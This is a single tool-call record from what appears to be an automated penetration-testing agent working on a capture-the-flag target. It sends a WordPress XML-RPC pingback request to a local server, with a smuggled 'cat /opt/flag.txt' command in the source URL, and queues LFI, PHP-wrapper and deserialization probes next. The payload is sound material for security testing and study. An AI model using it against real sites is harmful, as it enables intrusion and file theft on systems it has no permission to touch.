# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect 200, check for command execution output or SSRF signals","directly_call_identifier":"wp_pingback_rce_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"\u003c?xml version=\"1.0\"?\u003e\n\u003cmethodCall\u003e\n\u003cmethodName\u003epingback.ping\u003c/methodName\u003e\n\u003cparams\u003e\n\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003ehttp://127.0.0.1:32905/?cmd=cat%20/opt/flag.txt\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\n\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003ehttp://127.0.0.1:32905/\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\n\u003c/params\u003e\n\u003c/methodCall\u003e","content-type":"text/xml","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/xmlrpc.php"},"next_movements":[{"id":"user_agent_php_serialize","op":"doing"},{"id":"theme_path_lfi","op":"doing"},{"id":"php_wrapper_test","op":"doing"},{"id":"lfi_param_fuzzing","op":"doing"}]}
```

